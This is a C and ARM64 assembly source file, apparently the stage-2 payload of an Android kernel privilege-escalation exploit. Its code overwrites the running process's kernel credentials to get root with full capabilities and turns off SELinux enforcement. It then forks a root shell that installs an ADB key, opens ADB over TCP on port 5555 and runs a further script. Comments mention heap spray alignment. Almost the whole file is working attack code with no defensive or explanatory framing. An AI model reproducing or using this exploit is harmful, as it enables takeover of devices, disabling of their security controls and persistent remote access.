/* v229 — Root + SELinux + fork ADB (dev recipe).
   Base = v200 template. PROVEN: UID 00000000 + SID + AB.

   STATUS: Root achieved (uid=0), SELinux off. ADB bring-up in progress.

   PADDING: pad[1]={0x55} gives b64=30500. b64=30552 not found for this
   code content after exhaustive search (uniform bytes, pad sizes 1-79).
   b64=30500 runs without rebooting (confirmed multiple times).
   If you need b64=30552, run the pad search script (see HANDOFF.md).

   DO NOT add heavy diagnostics (rc.sh poll children, reverse shell, modprobe,
   massive print blocks). Those change s2 size and break heap spray alignment.
   Only add minimal fork+exec command changes. */
typedef unsigned long u64;
typedef unsigned int u32;
typedef unsigned char u8;
static u64 g_b;
static void(*g_r)(u64,u64*);
static u64 rp(u64 a){u64 d;g_r(a&~0xfffUL,&d);return*(volatile u64*)(g_b+0x98b0)+0x10000;}
static u64 rr(u64 pa){u64 b=rp(pa);return*(volatile u64*)(b+(pa&0xfff));}
static void ps(const char*s){u64 n=0;while(s[n])n++;register u64 x0 asm("x0")=1;register u64 x1 asm("x1")=(u64)s;register u64 x2 asm("x2")=n;register u64 x8 asm("x8")=0x40;__asm__ volatile("svc #0":"+r"(x0):"r"(x1),"r"(x2),"r"(x8):"memory");}
static char xc(int v){return v<10?'0'+v:'a'+v-10;}
static void ph(u32 v){char b[9];for(int i=7;i>=0;i--){b[i]=xc(v&0xf);v>>=4;}b[8]=0;ps(b);}

static const volatile u8 pad[6] __attribute__((section(".pad"),used)) = {0x0b,0x01,0x01,0x01,0x01,0x01};
#define IT 0x42b61280UL
#define DELTA 0xffffff7fc0000000UL

__attribute__((section(".text.myroot"),used))void myroot(void){
    u64 b=((u64)&myroot&~0xfffUL)-0x5000;
    u32 w=0x14000000|(((0x6000UL-0x245cUL)>>2)&0x3ffffff);
    *(volatile u32*)(b+0x245c)=w;
    *(volatile u32*)(b+0x5b0c)=w-0xdac;
    __asm__ volatile("mov x8,%0\n\tdc cvau,x8\n\tic ivau,x8\n\tmov x8,%1\n\tdc cvau,x8\n\tic ivau,x8\n\tdsb ish\n\tisb"
        ::"r"(b+0x245c),"r"(b+0x5b0c):"x8");
    __asm__ volatile("mov x8,%0\n\tbr x8"::"r"(b+0x549c):"x8");__builtin_unreachable();
}

__attribute__((section(".text.stage2"),used))void stage2(void){
    g_b=((u64)&stage2&~0xfffUL)-0x6000;
    g_r=(void(*)(u64,u64*))(g_b+0x7cc4);
    /* Fix PTE template: AttrIndx=4 (cacheable), AP=01, DBM=1 */
    {volatile u64*t=(volatile u64*)(g_b+0x98b8);
     *t=((*t&~0xdcUL)|0x50UL)|(1UL<<51);}

    /* Patch g_r mprotect toggle: csinc x2,x8,xzr,eq -> mov x2,#3 */
    {int patched=0;
     for(int i=0;i<80;i++){
         volatile u32*p=(volatile u32*)((u64)g_r+i*4);
         if(*p==0x9a9f0502u){*p=0xd2800062u;
             __asm__ volatile("dc cvau,%0\n\tic ivau,%0\n\tdsb ish\n\tisb"::"r"((u64)p):"memory");
             patched=1;break;}}
     (void)patched;}

    ps("S2\n");
    /* Validate init_task by checking swapper comm string */
    if(rr(IT+0x7a8)!=0x2f72657070617773UL){ps("NI\n");goto done;}
    ps("OK\n");

    /* mprotect alias page RW */
    {register u64 x0 asm("x0")=(*(volatile u64*)(g_b+0x98b0))+0x10000;
     register u64 x1 asm("x1")=0x1000;
     register u64 x2 asm("x2")=3;
     register u64 x8 asm("x8")=226;
     __asm__ volatile("svc #0":"+r"(x0):"r"(x1),"r"(x2),"r"(x8):"memory");}

    /* getpid */
    u32 pid;
    {register u64 r asm("x0");register u64 n asm("x8")=172;
     __asm__ volatile("svc #0":"+r"(r):"r"(n):"memory");pid=(u32)r;}
    /* Walk task list to find our task (proven in dex task) */
    u64 found=0;
    int wi=0;
    for(int att=0;att<4&&!found;att++){
        u64 cur=rr(IT+0x4d8);
        for(int i=0;i<200;i++){
            u64 np=(cur-0x4d0)-DELTA;
            if(np<0x40000000UL||np>=0x200000000UL){wi=i;break;}
            u32 tp=(u32)rr(np+0x5d8);
            if(tp==pid){found=np;wi=i;break;}
            cur=rr(np+0x4d8);
            if(!cur||((cur>>48)!=0xffff)){wi=i;break;}
        }
    }
    if(!found){ps("NF\n");goto done;}
    ps("FK\n");

    /* Validate cred pointer */
    u64 cv=rr(found+0x790),rv=rr(found+0x798);
    if(cv!=rv||cv<0xffffff8000000000UL||cv>=0xffffff9000000000UL){ps("E\n");goto done;}
    u64 cp=cv-DELTA;
    if(cp<0x40000000UL||cp>=0x200000000UL){ps("E\n");goto done;}
    ps("C2\n");

    /* Patch cred: zero uid/gid, full caps */
    u64 cb=rp(cp),co=cp&0xfff;
    {volatile u32*p=(volatile u32*)(cb+co+0x04);for(int j=0;j<8;j++)p[j]=0;}
    {volatile u64*p=(volatile u64*)(cb+co+0x28);for(int j=0;j<5;j++)p[j]=0x1ffffffffffUL;}
    __asm__ volatile("dsb ish":::"memory");
    ps("C3\n");

    /* Verify root */
    {register u64 r asm("x0");register u64 n asm("x8")=174;
     __asm__ volatile("svc #0":"+r"(r):"r"(n):"memory");
     ps("UID ");ph((u32)r);ps("\n");}

    /* Disable SELinux — write only the u8 enforcing byte. A 32-bit zero
       also clobbers checkreqprot/initialized, leaving the policy
       "not initialized": new files get no label and restorecon/pm install
       fail with "Failed rename". */
    {u64 sep=0x42cbd8b8UL;
     u64 sa=rp(sep&~0xfffUL);
     *(volatile u8*)(sa+(sep&0xfff))=0;
     ps("SID\n");}

    /* Fork root child — inherits patched cred. execve errno on fail. */
    {register u64 r0 asm("x0")=17;register u64 r8 asm("x8")=220;
     __asm__ volatile("mov x1,xzr\nmov x2,xzr\nmov x3,xzr\nmov x4,xzr\nsvc #0"
       :"+r"(r0):"r"(r8):"x1","x2","x3","x4","memory");
     if(!r0){
       ps("CH\n");
       char pbuf[16]="/system/bin/sh",cbuf[4]="-c";
       char mbuf[512];
       /* Ends by running rc.sh (written by root_adb.js) as root. The 42
          trailing spaces keep this string at 339 bytes so the stage2
          .rodata layout and prebuilt payload size stay unchanged. */
       const char*src="echo -1000>/proc/self/oom_score_adj;echo R>rc_out.txt;id>>rc_out.txt;"
         "cp adbkey.pub /data/misc/adb/adb_keys;chmod 644 /data/misc/adb/adb_keys;"
         "echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555;"
         "echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd;sh rc.sh;"
         "                                          ";
       int i=0;while(src[i]&&i<511){mbuf[i]=src[i];i++;}mbuf[i]=0;
       const char*v[]={pbuf,cbuf,mbuf,0};
       register u64 e0 asm("x0")=(u64)v[0];register u64 e1 asm("x1")=(u64)v;
       register u64 e2 asm("x2")=0;register u64 e8 asm("x8")=221;
       __asm__ volatile("svc #0":"+r"(e0):"r"(e1),"r"(e2),"r"(e8));
       ps("XE");ph((u32)(-(long)e0));ps("\n");
       __builtin_unreachable();
     }
     ps("AB\n");
     /* Bounded wait4 — dex stays alive while child runs, ~24s cap */
     {u64 ts[2]={0,150000000};
      for(int i=0;i<160;i++){
        register u64 w0 asm("x0")=r0;
        __asm__ volatile("mov x1,xzr\nmov x2,#1\nmov x3,xzr\nmov x8,#260\nsvc #0"
          :"+r"(w0)::"x1","x2","x3","x8","memory");
        if((long)w0>0)break;
        register u64 v0 asm("x0")=(u64)ts;
        __asm__ volatile("mov x1,xzr\nmov x8,#96\nsvc #0"
          :"+r"(v0)::"x1","x8","memory");}}}

done:ps("DN\n");
    __asm__ volatile("mov x8,%0\n\tbr x8"::"r"(g_b+0x2460):"x8");__builtin_unreachable();
}
